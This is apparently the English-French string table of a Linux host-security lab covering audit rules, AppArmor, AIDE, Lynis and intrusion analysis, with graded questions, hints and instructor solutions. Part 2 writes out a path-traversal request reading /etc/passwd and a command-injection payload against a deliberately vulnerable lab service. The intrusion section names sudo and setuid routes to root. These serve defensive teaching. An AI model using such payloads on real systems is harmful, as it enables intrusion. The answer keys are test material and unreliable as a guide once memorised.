5. `aa-enforce`, start the service again, test everything again, **and** test what must be refused.

In a message, `profile=` is the profile, `name=` the file, `requested_mask=` the access that was asked (`c` = create: the rule
wants `w`), `denied_mask=` the one refused. A capability has `capname=` instead.
`ausearch -m AVC` does not find these messages: use `grep`.
""": """

1. `aa-autodep /usr/local/bin/thermo` écrit un premier profil, presque vide, en mode *complain* (ou écrivez le fichier vous-même,
   avec `flags=(complain)` avant l'accolade).
2. Redémarrez le service et faites-lui faire **tout** ce qu'il fait dans une journée normale : chaque page, chaque programme qu'il
   lance.
3. Lisez ce qui manquait. Quand auditd fonctionne, les messages d'AppArmor sont dans son journal :

```
grep 'apparmor="ALLOWED"' /var/log/audit/audit.log      # complain : autorisé, serait refusé
grep 'apparmor="DENIED"' /var/log/audit/audit.log       # enforce : refusé
```

4. Ajoutez les règles : à la main, ou avec `aa-logprof`, qui lit le journal et pose une question par message. La lettre entre
   parenthèses est la touche à presser (`h` = `ix`, `a` = autoriser la proposition entre crochets, `d` = refuser, `s` =
   enregistrer), un numéro choisit une autre proposition. **Lisez avant de presser** : la première proposition est souvent une
   *abstraction* faite pour un autre genre de programme, bien plus large que ce qu'il vous faut ; prenez la ligne qui contient le
   chemin, puis remplacez dans le profil le fichier par son répertoire. Pour le réseau, il propose les ports d'une seule
   connexion : écrivez vous-même `network inet stream,`.
5. `aa-enforce`, redémarrez le service, testez tout de nouveau, **et** testez ce qui doit être refusé.

Dans un message, `profile=` est le profil, `name=` le fichier, `requested_mask=` l'accès demandé (`c` = créer : la règle demande
`w`), `denied_mask=` celui qui est refusé. Une capacité a `capname=` à la place.
`ausearch -m AVC` ne trouve pas ces messages : utilisez `grep`.
""",
    "AIDE: which files changed": "AIDE : quels fichiers ont changé",
    """

AIDE goes through the files that its configuration names, and writes what it sees of them (owner, rights, size, hash of the
content) in a **reference**. Later, it does so again and shows the differences.

```
# /etc/aide/aide.conf
database_in=file:/var/lib/aide/aide.db              # the reference that a check reads
database_out=file:/var/lib/aide/aide.db.new         # where --init writes

Strict = p+u+g+s+m+sha256                           # a group of attributes, with a name of your choice
/etc Strict                                         # a path (a regular expression) and what is watched of it
/opt/thermo Strict
!/opt/thermo/tmp                                    # left out
```

`p` rights, `u` owner, `g` group, `s` size, `m` date of the content, `sha256` hash. **The hash matters**: whoever replaces a
file can give it the same size and the same date.

```
aide --config /etc/aide/aide.conf --config-check
aide --config /etc/aide/aide.conf --init            # then: mv aide.db.new aide.db
aide --config /etc/aide/aide.conf --check
```

- `--init` writes to `database_out`: the new reference is used only once you have renamed it. A check never changes anything.
- Leave out what changes all the time (caches, sessions): a report of a hundred lines is not read.
- In a report, `f++++` is a new file, `f----` a file that is gone; `f = ... mc. H` a changed one, each letter an attribute that
  differs. The details are below, old value on the left, new value on the right.
- After changes that you made or accept, make a new reference; else each check shows them again.

**Whoever is root can make the reference again** after their changes: the check then finds nothing. The reference must be kept
where the machine cannot change it, and brought back for a check: `database_in` names the copy.
""": """

AIDE parcourt les fichiers que sa configuration nomme, et écrit ce qu'il en voit (propriétaire, droits, taille, empreinte du
contenu) dans une **référence**. Plus tard, il recommence et montre les différences.

```
# /etc/aide/aide.conf
database_in=file:/var/lib/aide/aide.db              # la référence que lit une vérification
database_out=file:/var/lib/aide/aide.db.new         # là où --init écrit

Strict = p+u+g+s+m+sha256                           # un groupe d'attributs, avec un nom de votre choix
/etc Strict                                         # un chemin (une expression régulière) et ce qui en est surveillé
/opt/thermo Strict
!/opt/thermo/tmp                                    # écarté
```

`p` droits, `u` propriétaire, `g` groupe, `s` taille, `m` date du contenu, `sha256` empreinte. **L'empreinte compte** : celui qui
remplace un fichier peut lui donner la même taille et la même date.

```
aide --config /etc/aide/aide.conf --config-check
aide --config /etc/aide/aide.conf --init            # puis : mv aide.db.new aide.db
aide --config /etc/aide/aide.conf --check
```

- `--init` écrit dans `database_out` : la nouvelle référence ne sert qu'une fois renommée par vous. Une vérification ne change
  jamais rien.
- Écartez ce qui change tout le temps (caches, sessions) : personne ne lit un rapport de cent lignes.
- Dans un rapport, `f++++` est un nouveau fichier, `f----` un fichier disparu ; `f = ... mc. H` un fichier modifié, chaque lettre
  étant un attribut qui diffère. Les détails sont en dessous, l'ancienne valeur à gauche, la nouvelle à droite.
- Après des changements que vous avez faits ou que vous acceptez, faites une nouvelle référence ; sinon chaque vérification les
  montre de nouveau.

**Celui qui est root peut refaire la référence** après ses changements : la vérification ne trouve alors rien. La référence doit
être gardée là où la machine ne peut pas la modifier, et rapportée pour une vérification : `database_in` nomme cette copie.
""",
    "Lynis: what is badly set": "Lynis : ce qui est mal réglé",
    """

`lynis audit system --quick` runs some 250 tests on the settings of a machine and changes nothing. A whole audit takes two to
three minutes here; a few tests take one second:

```
lynis audit system --quick --tests "SSH-7408 TIME-3104"
lynis show details SSH-7408                         # what this test saw in the last audit
```

The screen shows the summary; `/var/log/lynis-report.dat` has one line per suggestion, `/var/log/lynis.log` each step
of each test.

**A suggestion is not an order.** Some do not apply to a machine, some are repaired another way, some would break it. The policy
of the organisation decides. What was decided not to apply is written in `/etc/lynis/custom.prf`, one line per test, and does not
come back in each report:

```
skip-test=TIME-3104
```

Three places where settings are easy to get wrong:

- **kernel settings** (`sysctl`): `sysctl -w name=value` changes the running kernel, a file of `/etc/sysctl.d` ending with
  `.conf` the next boots. Both are needed; `sysctl -p FILE` applies a file.
- **modules**: `install NAME /bin/false` in a file of `/etc/modprobe.d` ending with `.conf` makes the loading of a module fail.
- **umask**: `UMASK` of `/etc/login.defs` is applied at each login by `pam_umask`, which then gives the group the rights of the owner when
  this group has the name of the account, as is usual on Debian (its option `nousergroups`, in `/etc/pam.d/common-session`, prevents
  this). `/etc/profile` and the files of `/etc/profile.d` come later. The only proof is to log in: `su - carol -c umask`.
""": """

`lynis audit system --quick` lance quelque 250 tests sur les réglages d'une machine et ne change rien. Un audit complet prend ici
deux à trois minutes ; quelques tests prennent une seconde :

```
lynis audit system --quick --tests "SSH-7408 TIME-3104"
lynis show details SSH-7408                         # ce que ce test a vu lors du dernier audit
```

L'écran montre le résumé ; `/var/log/lynis-report.dat` a une ligne par suggestion, `/var/log/lynis.log` chaque étape de chaque
test.

**Une suggestion n'est pas un ordre.** Certaines ne s'appliquent pas à une machine, d'autres se corrigent autrement, d'autres
encore l'empêcheraient de fonctionner. C'est la politique de l'organisation qui décide. Les tests qu'on a jugés sans objet
s'écrivent dans `/etc/lynis/custom.prf`, une ligne par test, et ne reviennent plus dans chaque rapport :

```
skip-test=TIME-3104
```

Trois endroits où l'on se trompe facilement :

- **réglages du noyau** (`sysctl`) : `sysctl -w nom=valeur` change le noyau en marche, un fichier de `/etc/sysctl.d` dont le nom
  se termine par `.conf` les démarrages suivants. Il faut les deux ; `sysctl -p FICHIER` applique un fichier.
- **modules** : `install NOM /bin/false` dans un fichier de `/etc/modprobe.d` dont le nom se termine par `.conf` fait échouer le
  chargement d'un module.
- **umask** : `UMASK` de `/etc/login.defs` est appliqué à chaque connexion par `pam_umask`, qui donne alors au groupe les droits
  du propriétaire quand ce groupe porte le nom du compte, comme c'est l'usage sur Debian (son option `nousergroups`, dans
  `/etc/pam.d/common-session`, l'empêche). `/etc/profile` et les fichiers de `/etc/profile.d` viennent après. La seule preuve est
  de se connecter : `su - carol -c umask`.
""",
    "Reading an intrusion": "Lire une intrusion",
    """

Work on copies, never on the machine first: each command you type there changes it. Then go **from the end to the
beginning**: a file that should not be there leads to the session that wrote it, the session to its login, the login to an
address.

1. **The files**: a report of AIDE gives the list of what changed. Some of it may be the work of an administrator.
2. **The session**: `ausearch -if` with the file (`-f NAME`) gives the event, hence `auid` and `ses`.
3. **The login** of that session: the address (`addr=`). A session at an unusual hour, from an unusual address, after a few failures,
   is a stolen password; hundreds of failures from one address are noise that never ends on the Internet.
4. **The way to root**: in the same session, the first program with `euid=0` that is not `sudo` itself. Two classics:
    - a rule of `sudo` that allows a program able to start another one (an editor, `awk`, `tar`...): one line, and it is a shell of
      root;
    - a program with the **setuid** bit that belongs to root: it runs with `euid=0` whoever starts it, while `uid` stays the account.
      `find / -xdev -perm -4000` lists them.
5. **What was left** to come back: an account, a key in `authorized_keys`, a program, a service started at each boot.

To clean up, take away **everything** the intruder left, close the way in and the way to root, and keep the rest. One thing
forgotten is enough for them to come back. On a real server, one installs the machine again: root may have
changed the tools you look with.
""": """

Travaillez sur des copies, jamais d'abord sur la machine : chaque commande que vous y tapez la modifie. Allez ensuite **de la fin
vers le début** : un fichier qui ne devrait pas être là mène à la session qui l'a écrit, la session à sa connexion, la connexion à
une adresse.

1. **Les fichiers** : un rapport d'AIDE donne la liste de ce qui a changé. Une partie peut être le travail d'un administrateur.
2. **La session** : `ausearch -if` avec le fichier (`-f NOM`) donne l'événement, donc `auid` et `ses`.
3. **La connexion** de cette session : l'adresse (`addr=`). Une session à une heure inhabituelle, depuis une adresse inhabituelle,
   après quelques échecs, est un mot de passe volé ; des centaines d'échecs depuis une seule adresse sont un bruit qui ne cesse
   jamais sur Internet.
4. **Le passage à root** : dans la même session, le premier programme avec `euid=0` qui n'est pas `sudo` lui-même. Deux
   classiques :
    - une règle de `sudo` qui autorise un programme capable d'en lancer un autre (un éditeur, `awk`, `tar`...) : une ligne, et
      c'est un shell root ;
    - un programme avec le bit **setuid** qui appartient à root : il s'exécute avec `euid=0` quel que soit celui qui le lance,
      alors que `uid` reste celui du compte. `find / -xdev -perm -4000` les liste.
5. **Ce qui a été laissé** pour revenir : un compte, une clé dans `authorized_keys`, un programme, un service lancé à chaque
   démarrage.

Pour nettoyer, retirez **tout** ce que l'intrus a laissé, fermez son accès et son passage à root, et gardez le reste. Un seul
oubli lui suffit pour revenir. Sur un vrai serveur, on réinstalle la machine : root a pu modifier les outils avec lesquels vous
regardez.
""",
    "Quick reference": "Aide-mémoire",
    """

| to do | command |
|-------|---------|
| become root | `sudo -i` |
| rules in the kernel; from the files | `auditctl -l`; `augenrules --load` |
| state of the audit (`enabled`, `lost`) | `auditctl -s` |
| write a line in the log | `auditctl -m 'some text'` |
| events of a key | `ausearch -i -k KEY` |
| what sudo allows an account | `sudo -l -U ACCOUNT` |
| state of AppArmor | `aa-status` |
| check a profile without loading it | `apparmor_parser -Q FILE` |
| ask a web service | `curl -i 'http://127.0.0.1:PORT/PAGE?name=VALUE'`; add `--data TEXT` for a POST |
| state, log of a service | `systemctl status NAME`, `journalctl -u NAME` |
| lock an account | `usermod -L ACCOUNT` |
| list the timers | `systemctl list-timers` |

Manual pages: `audit.rules(7)`, `auditctl(8)`, `ausearch(8)`, `auditd.conf(5)`, `apparmor.d(5)`, `aide.conf(5)`,
`lynis(8)`, `systemd.timer(5)`.
""": """

| à faire | commande |
|---------|----------|
| devenir root | `sudo -i` |
| règles dans le noyau ; depuis les fichiers | `auditctl -l` ; `augenrules --load` |
| état de l'audit (`enabled`, `lost`) | `auditctl -s` |
| écrire une ligne dans le journal | `auditctl -m 'un texte'` |
| événements d'une clé | `ausearch -i -k CLÉ` |
| ce que sudo permet à un compte | `sudo -l -U COMPTE` |
| état d'AppArmor | `aa-status` |
| vérifier un profil sans le charger | `apparmor_parser -Q FICHIER` |
| interroger un service web | `curl -i 'http://127.0.0.1:PORT/PAGE?name=VALEUR'` ; ajoutez `--data TEXTE` pour un POST |
| état, journal d'un service | `systemctl status NOM`, `journalctl -u NOM` |
| verrouiller un compte | `usermod -L COMPTE` |
| lister les timers | `systemctl list-timers` |

Pages de manuel : `audit.rules(7)`, `auditctl(8)`, `ausearch(8)`, `auditd.conf(5)`, `apparmor.d(5)`, `aide.conf(5)`,
`lynis(8)`, `systemd.timer(5)`.
""",
    "Part 1: play a day of work on audit (a few seconds).": "Partie 1 : jouer une journée de travail sur audit (quelques secondes).",
    "Part 3: play a week on integrity, once its reference is on vault.": "Partie 3 : jouer une semaine sur integrity, une fois sa référence sur vault.",
    "Start part 1 again: the machine audit as at the beginning.": "Recommencer la partie 1 : la machine audit comme au début.",
    "Start part 2 again: the machine confine as at the beginning.": "Recommencer la partie 2 : la machine confine comme au début.",
    "Start part 3 again: the machine integrity as at the beginning, its reference on vault removed.": "Recommencer la partie 3 : la machine integrity comme au début, sa référence sur vault supprimée.",
    "Start part 4 again: the machine posture as at the beginning.": "Recommencer la partie 4 : la machine posture comme au début.",
    "Start part 5 again: the machine breach as at the beginning.": "Recommencer la partie 5 : la machine breach comme au début.",
    "Start part 6 again: the machine refused as at the beginning.": "Recommencer la partie 6 : la machine refused comme au début.",
    "Part 1: solution (the rules, the retention; answers typed).": "Partie 1 : solution (les règles, la conservation du journal ; réponses saisies).",
    "Part 2: solution (the profile of the service).": "Partie 2 : solution (le profil du service).",
    "Part 3: solution (the reference, the week, the repair; answers typed).": "Partie 3 : solution (la référence, la semaine, la réparation ; réponses saisies).",
    "Part 4: solution (four findings, two tests left out).": "Partie 4 : solution (quatre constats, deux tests écartés).",
    "Part 5: solution (answers typed, the machine cleaned).": "Partie 5 : solution (réponses saisies, la machine nettoyée).",
    "Part 6: solution (the profile repaired).": "Partie 6 : solution (le profil réparé).",
    "Bonus: solution (the audit log sent to vault).": "Bonus : solution (le journal d'audit envoyé à vault).",
    "Bonus: solution (the check of the night), with part 3.": "Bonus : solution (la vérification de la nuit), avec la partie 3.",
    "Bonus: solution (the profile of the helper), with part 2.": "Bonus : solution (le profil du programme auxiliaire), avec la partie 2.",
    "Bonus: solution (the rules locked), with part 1.": "Bonus : solution (les règles verrouillées), avec la partie 1.",
    "Reference solution: every part and every bonus, answers typed.": "Solution de référence : toutes les parties et tous les bonus, réponses saisies.",
    "a new password lasts **{max} days** at most and **{min}** at least (`/etc/login.defs`)": "un nouveau mot de passe dure **{max} jours** au plus et **{min}** au moins (`/etc/login.defs`)",
    "the umask is **027**: as `UMASK` in `/etc/login.defs`, and in fact when an account logs in": "le umask est **027** : comme `UMASK` dans `/etc/login.defs`, et en pratique quand un compte se connecte",
    "now and after a boot: {settings}": "maintenant et après un démarrage : {settings}",
    "`/etc/issue.net` holds this line and nothing else: `{banner}`": "`/etc/issue.net` contient cette ligne et rien d'autre : `{banner}`",
    "the four protocols that this test names can never be loaded (`/etc/modprobe.d`)": "les quatre protocoles que ce test nomme ne peuvent jamais être chargés (`/etc/modprobe.d`)",
    "the driver `usb-storage` can never be loaded (`/etc/modprobe.d`)": "le pilote `usb-storage` ne peut jamais être chargé (`/etc/modprobe.d`)",
    "`/etc/cron.d`, `/etc/cron.daily`, `/etc/cron.weekly` and `/etc/ssh/sshd_config` are for root alone (`rwx------`, `rw-------`)": "`/etc/cron.d`, `/etc/cron.daily`, `/etc/cron.weekly` et `/etc/ssh/sshd_config` sont réservés à root (`rwx------`, `rw-------`)",
    "`auditd` runs, now and after a boot": "`auditd` fonctionne, maintenant et après un démarrage",
    "A host that watches itself: this session": "Un hôte qui se surveille lui-même : cette séance",
    """
Read the **Informations** tab first: it is the course of this lab. Then open a terminal on the machine of the part you want to
do. The parts are **independent**, in any order.

| part | machine | what is there |
|------|---------|---------------|
| 1 | `audit` | four people at work, a service, and an audit without any rule |
| 2 | `confine` | the web service `{web}`, which works and trusts what it is sent |
| 3 | `integrity`, `vault` | programs, settings and a web site to watch |
| 4 | `posture` | a machine with the settings of its installation |
| 5 | `breach` | what was kept of the night of an intrusion |
| 6 | `refused` | the service `{stopped}`, stopped by its own AppArmor profile |

- You log in as **`admin`**, who has every right through `sudo` (`sudo -i` opens a shell of root). No password is asked.
- `admin` logs in to `vault` from every machine with a key: `ssh vault`, `scp FILE vault:/srv/...`. From a shell of root, name
  the account and its key: `scp -i {key} FILE admin@vault:/srv/...`.
- Each machine is a small system with a kernel of its own: you may `reboot` it (about ten seconds, the terminal comes back by
  itself).
- Leave `sshd` and its settings alone: your terminals and the evaluation go through it.
- Two states play what happens on the machines: *a day of work on audit* (part 1) and *a week on integrity* (part 3). The states
  *Start part N again* give a machine back as at the beginning; what you did on it is lost.

The evaluation looks at what the rules record, what the services do and what the files are, not at how you wrote it.
""": """
Lisez d'abord l'onglet **Informations** : c'est le cours de ce TP. Ouvrez ensuite un terminal sur la machine de la partie que vous
voulez faire. Les parties sont **indépendantes**, dans l'ordre que vous voulez.

| partie | machine | ce qui s'y trouve |
|--------|---------|-------------------|
| 1 | `audit` | quatre personnes au travail, un service, et un audit sans aucune règle |
| 2 | `confine` | le service web `{web}`, qui fonctionne et fait confiance à ce qu'on lui envoie |
| 3 | `integrity`, `vault` | des programmes, des réglages et un site web à surveiller |
| 4 | `posture` | une machine avec les réglages de son installation |
| 5 | `breach` | ce qui a été conservé de la nuit d'une intrusion |
| 6 | `refused` | le service `{stopped}`, arrêté par son propre profil AppArmor |

- Vous vous connectez en tant que **`admin`**, qui a tous les droits avec `sudo` (`sudo -i` ouvre un shell root). Aucun mot de
  passe n'est demandé.
- `admin` se connecte à `vault` depuis toutes les machines avec une clé : `ssh vault`, `scp FICHIER vault:/srv/...`. Depuis un
  shell root, nommez le compte et sa clé : `scp -i {key} FICHIER admin@vault:/srv/...`.
- Chaque machine est un petit système avec son propre noyau : vous pouvez la redémarrer avec `reboot` (une dizaine de secondes, le
  terminal revient tout seul).
- Ne touchez pas à `sshd` ni à ses réglages : vos terminaux et l'évaluation passent par lui.
- Deux états jouent ce qui se passe sur les machines : *une journée de travail sur audit* (partie 1) et *une semaine sur integrity*
  (partie 3). Les états *Recommencer la partie N* remettent une machine comme au début ; ce que vous y avez fait est perdu.

L'évaluation regarde ce que les règles enregistrent, ce que les services font et l'état des fichiers, pas la façon dont vous l'avez
écrit.
""",
    """
**For the instructor.** Each question ends with its solution, computed for the values of this project. The state `final`
applies every part and every bonus with the answers typed; `solve_part1` to `solve_part6` and `solve_bonus_...` do one at a time
(the bonuses `nightly`, `helper` and `locked` with the part that they build on). The machines are User Mode Linux guests, each
with a kernel of its own; the commands of the lab and of the evaluation run there with `auid=0`, so a rule about people
(`auid>=1000`) does not record them.
""": """
**Pour l'enseignant.** Chaque question se termine par sa solution, calculée pour les valeurs de ce projet. L'état `final` applique
toutes les parties et tous les bonus, réponses saisies ; `solve_part1` à `solve_part6` et `solve_bonus_...` en font un à la fois
(les bonus `nightly`, `helper` et `locked` avec la partie sur laquelle ils s'appuient). Les machines sont des invités User Mode
Linux, chacun avec son propre noyau ; les commandes du TP et de l'évaluation s'y exécutent avec `auid=0` : une règle sur les
personnes (`auid>=1000`) ne les enregistre donc pas.
""",
    "Part 1 - Who did what": "Partie 1 - Qui a fait quoi",
    "Three audit rules that last": "Trois règles d'audit qui durent",
    """
Sections @@ref:auid@@ and @@ref:rules@@. On `audit`, write rules that record:

| key | what is recorded |
|-----|------------------|
| `{key_conf}` | each change of the file `{conf}`, content or rights, **whoever** makes it, a service included |
| `{key_tree}` | each time a **person** reads, changes or deletes something in `{tree}`, as themselves or through `sudo` |
| `{key_root}` | each program that a **person** starts and that has the rights of root (`euid`), `sudo` itself included |

The service `{service}` reads and writes in `{tree}` every twenty seconds: this must **not** be recorded with the key `{key_tree}`.

Then:

1. the rules must be loaded at each boot;
2. the log must keep **{files} files** of **{mib} MiB**, now and after a boot.

Checked: your rules are given a list of events, some to record, some not. The key counts.
""": """
Sections @@ref:auid@@ et @@ref:rules@@. Sur `audit`, écrivez des règles qui enregistrent :

| clé | ce qui est enregistré |
|-----|-----------------------|
| `{key_conf}` | chaque modification du fichier `{conf}`, contenu ou droits, **quel qu'en soit l'auteur**, y compris un service |
| `{key_tree}` | chaque fois qu'une **personne** lit, modifie ou supprime quelque chose dans `{tree}`, sous son compte ou avec `sudo` |
| `{key_root}` | chaque programme qu'une **personne** lance et qui a les droits de root (`euid`), `sudo` lui-même compris |

Le service `{service}` lit et écrit dans `{tree}` toutes les vingt secondes : cela ne doit **pas** être enregistré avec la clé
`{key_tree}`.

Ensuite :

1. les règles doivent être chargées à chaque démarrage ;
2. le journal doit conserver **{files} fichiers** de **{mib} Mio**, maintenant et après un démarrage.

Ce qui est vérifié : vos règles reçoivent une liste d'événements, certains à enregistrer, d'autres non. La clé compte.
""",
    """
**Hint 1.** Try each rule with `auditctl`, do what it must record, look with `ausearch -i -k KEY -ts recent`, then do what it must
not record. Section @@ref:rules@@ has an example near each of the three, and says where the rules are kept. "A person" is
two conditions (section @@ref:auid@@).
""": """
**Indice 1.** Essayez chaque règle avec `auditctl`, faites ce qu'elle doit enregistrer, regardez avec `ausearch -i -k CLÉ -ts recent`,
puis faites ce qu'elle ne doit pas enregistrer. La section @@ref:rules@@ a un exemple proche de chacune des trois, et dit où les
règles se conservent. « Une personne », ce sont deux conditions (section @@ref:auid@@).
""",
    """
**Hint 2.**

- First rule: a watch, or `path=`; `w` for the content, `a` for the rights.
- Second rule: `dir=`, `perm=` and the two conditions on `auid`. A watch (`-w`) cannot do it: it takes no condition.
- Third rule: the calls that start a program, `euid=0`, and the same two conditions.
- The file goes in `/etc/audit/rules.d`; its name ends with `.rules`; `augenrules --load`, then `auditctl -l`.
- `num_logs` and `max_log_file` of `/etc/audit/auditd.conf`, then `systemctl restart auditd`.
""": """
**Indice 2.**

- Première règle : une surveillance (`-w`), ou `path=` ; `w` pour le contenu, `a` pour les droits.
- Deuxième règle : `dir=`, `perm=` et les deux conditions sur `auid`. Une surveillance (`-w`) n'y suffit pas : elle n'accepte aucune
  condition.
- Troisième règle : les appels qui lancent un programme, `euid=0`, et les deux mêmes conditions.
- Le fichier va dans `/etc/audit/rules.d` ; son nom se termine par `.rules` ; `augenrules --load`, puis `auditctl -l`.
- `num_logs` et `max_log_file` de `/etc/audit/auditd.conf`, puis `systemctl restart auditd`.
""",
    """
**Hint 3.** The second rule, on one line of a file of `/etc/audit/rules.d`:

```
{rule}
```

The third one has `-S execve,execveat -F euid=0` in place of `dir=` and `perm=`, and its own key.
""": """
**Indice 3.** La deuxième règle, sur une seule ligne d'un fichier de `/etc/audit/rules.d` :

```
{rule}
```

La troisième a `-S execve,execveat -F euid=0` à la place de `dir=` et de `perm=`, et sa propre clé.
""",
    """
**Solution.** In `{rules_file}`:

```
{rules}
```

In `/etc/audit/auditd.conf`: `max_log_file = {mib}` and `num_logs = {files}`. Then `augenrules --load` and
`systemctl restart auditd`.

`auid!=unset` is needed: `unset` is the largest number, so `auid>=1000` alone takes every service.
""": """
**Solution.** Dans `{rules_file}` :

```
{rules}
```

Dans `/etc/audit/auditd.conf` : `max_log_file = {mib}` et `num_logs = {files}`. Puis `augenrules --load` et
`systemctl restart auditd`.

`auid!=unset` est nécessaire : `unset` est le plus grand nombre, donc `auid>=1000` seul prend aussi tous les services.
""",
    "the changes of the file are recorded, and nothing else with this key": "les modifications du fichier sont enregistrées, et rien d'autre avec cette clé",
    "what people do in the directory is recorded, not what the service does": "ce que les personnes font dans le répertoire est enregistré, pas ce que fait le service",
    "the programs that people run as root are recorded, no other one": "les programmes que les personnes exécutent en tant que root sont enregistrés, et aucun autre",
    "the rule about the file is loaded at each boot": "la règle sur le fichier est chargée à chaque démarrage",
    "the rule about the directory is loaded at each boot": "la règle sur le répertoire est chargée à chaque démarrage",
    "the rule about root is loaded at each boot": "la règle sur root est chargée à chaque démarrage",
    "the size and the number of the files of the log, in the file and in auditd": "la taille et le nombre des fichiers du journal, dans le fichier et dans auditd",
    "A day of work": "Une journée de travail",
    """
Section @@ref:ausearch@@. Your three rules are loaded? Apply the state *Part 1: play a day of work on audit*. In a few
seconds, {people} log in and work, all as they do every day. Then ask the log. You may play the same day again, if a rule
was not right.
""": """
Section @@ref:ausearch@@. Vos trois règles sont chargées ? Appliquez l'état *Partie 1 : jouer une journée de travail sur audit*. En
quelques secondes, {people} se connectent et travaillent, comme tous les jours. Interrogez ensuite le journal. Vous pouvez rejouer
la même journée, si une règle n'était pas bonne.
""",
    """
**Hint 1.** One `ausearch -i -k KEY` per question, with the three keys of the question above. In the `SYSCALL` record, `auid=` is the
person and `exe=` the program. The lines with `exe=/usr/sbin/auditctl` are you, when you loaded the rules.
""": """
**Indice 1.** Un `ausearch -i -k CLÉ` par question, avec les trois clés de la question précédente. Dans l'enregistrement `SYSCALL`,
`auid=` est la personne et `exe=` le programme. Les lignes avec `exe=/usr/sbin/auditctl`, c'est vous, quand vous avez chargé les
règles.
""",
    """
**Hint 2.**

- `ausearch -i -k KEY -ts recent | grep -E 'SYSCALL|PATH'` leaves out the lines you do not need.
- The file that was read: `ausearch -i -k KEY -f NAME`.
- The shell of root is a program too (`exe=/usr/bin/dash`): look at what has the same `ses=` just after it.
""": """
**Indice 2.**

- `ausearch -i -k CLÉ -ts recent | grep -E 'SYSCALL|PATH'` écarte les lignes dont vous n'avez pas besoin.
- Le fichier qui a été lu : `ausearch -i -k CLÉ -f NOM`.
- Le shell root est lui aussi un programme (`exe=/usr/bin/dash`) : regardez ce qui a le même `ses=` juste après lui.
""",
    """
**Hint 3.** For the last question, `ausearch -i -k {key} -ts recent | grep type=EXECVE` lists the commands in their order: the
one that follows `a0=sudo a1=sh`, then `a0=sh`, is the one you want. `ausearch -i -a NUMBER` shows a whole event, with `exe=`.
""": """
**Indice 3.** Pour la dernière question, `ausearch -i -k {key} -ts recent | grep type=EXECVE` liste les commandes dans leur ordre :
celle qui suit `a0=sudo a1=sh`, puis `a0=sh`, est celle que vous cherchez. `ausearch -i -a NUMÉRO` montre un événement entier, avec
`exe=`.
""",
    """
**Solution.** `{conf_by}` changed the file with `{conf_tool}`; `{read_by}` read `{read_file}`; the shell of root was that of
`{root_by}`, who ran `{root_tool}` in it. The journal of `sudo` says no more than `sh` about this one: that is what the
audit adds.

```
ausearch -i -k {key_conf} | grep SYSCALL
ausearch -i -k {key_tree} -f {read_file} | grep SYSCALL
ausearch -i -k {key_root} | grep -E 'SYSCALL|EXECVE'
```
""": """
**Solution.** `{conf_by}` a modifié le fichier avec `{conf_tool}` ; `{read_by}` a lu `{read_file}` ; le shell root était celui de
`{root_by}`, qui y a lancé `{root_tool}`. Pour ce dernier, le journal de `sudo` ne dit rien de plus que `sh` : c'est ce que
l'audit apporte.

```
ausearch -i -k {key_conf} | grep SYSCALL
ausearch -i -k {key_tree} -f {read_file} | grep SYSCALL
ausearch -i -k {key_root} | grep -E 'SYSCALL|EXECVE'
```
""",
    """
**Questions.**

- Who changed `{conf}` (the account)? @@{{conf_by:[a-z]+}}@@
- With which program (its full path)? @@{{conf_tool:[^ ]+}}@@
- Who read `{tree}/{read_file}`? @@{{read_by:[a-z]+}}@@
- Somebody opened a shell of root and ran one program in it. Which one (its full path)? @@{{root_tool:[^ ]+}}@@
""": """
**Questions.**

- Qui a modifié `{conf}` (le compte) ? @@{{conf_by:[a-z]+}}@@
- Avec quel programme (son chemin complet) ? @@{{conf_tool:[^ ]+}}@@
- Qui a lu `{tree}/{read_file}` ? @@{{read_by:[a-z]+}}@@
- Quelqu'un a ouvert un shell root et y a lancé un seul programme. Lequel (son chemin complet) ? @@{{root_tool:[^ ]+}}@@
""",
    "who changed the file": "qui a modifié le fichier",
    "with which program": "avec quel programme",
    "who read the document": "qui a lu le document",
    "what was run in the shell of root": "ce qui a été lancé dans le shell root",
    "Part 2 - A program in its cage": "Partie 2 - Un programme dans sa cage",
    "An AppArmor profile for a web service": "Un profil AppArmor pour un service web",
    """
Sections @@ref:apparmor@@ and @@ref:profile@@. On `confine`, the service `{name}` (`{program}`, a Python script, account `{name}`)
listens on `127.0.0.1:{port}`. This is **all** that it has to do:

| request | what the service does |
|---------|-----------------------|
| `GET /` | sends `{pages}/index.html` |
| `GET /document?name={document}` | sends a file of `{documents}`, or of a directory below |
| `GET /note?name=N`, `POST /note?name=N` | sends, or adds to, the file `N` of `{notes}` |
| `GET /summary?of={document}` | runs `{helper}` on a document and sends what it prints |

It writes a line per request in `{log}`; its settings are in `{conf}`.

The author trusted everybody. See for yourself:

```
curl 'http://127.0.0.1:{port}/document?name=../../../../../../etc/passwd'
curl 'http://127.0.0.1:{port}/summary?of={document}%3Bid'
```

The first one reads any file that the account can read; the second one runs any command (`%3B` is `;`). With `POST /note` one
writes anywhere the account may, its own settings included.

You cannot change the program. Write an AppArmor profile under which the service still does all its work, and these four
attacks fail:

- reading a file that is not its own (for instance those of `{secret}`);
- writing outside `{notes}` and its log;
- changing `{conf}`;
- running another program than those it needs.

The profile must be in *enforce* mode, now and after a boot.
""": """
Sections @@ref:apparmor@@ et @@ref:profile@@. Sur `confine`, le service `{name}` (`{program}`, un script Python, compte `{name}`)
écoute sur `127.0.0.1:{port}`. Voici **tout** ce qu'il a à faire :

| requête | ce que fait le service |
|---------|------------------------|
| `GET /` | envoie `{pages}/index.html` |
| `GET /document?name={document}` | envoie un fichier de `{documents}`, ou d'un de ses sous-répertoires |
| `GET /note?name=N`, `POST /note?name=N` | envoie le fichier `N` de `{notes}`, ou y ajoute du texte |
| `GET /summary?of={document}` | lance `{helper}` sur un document et envoie ce qu'il affiche |

Il écrit une ligne par requête dans `{log}` ; ses réglages sont dans `{conf}`.

Son auteur faisait confiance à tout le monde. Voyez vous-même :

```
curl 'http://127.0.0.1:{port}/document?name=../../../../../../etc/passwd'
curl 'http://127.0.0.1:{port}/summary?of={document}%3Bid'
```

La première commande lit n'importe quel fichier que le compte peut lire ; la seconde exécute n'importe quelle commande (`%3B` est
`;`). Avec `POST /note`, on écrit partout où le compte en a le droit, y compris dans ses propres réglages.

Vous ne pouvez pas changer le programme. Écrivez un profil AppArmor sous lequel le service fait toujours tout son travail, et sous
lequel ces quatre attaques échouent :

- lire un fichier qui n'est pas le sien (par exemple ceux de `{secret}`) ;
- écrire ailleurs que dans `{notes}` et dans son journal ;
- modifier `{conf}` ;
- lancer un autre programme que ceux dont il a besoin.

Le profil doit être en mode *enforce*, maintenant et après un démarrage.
""",
    """
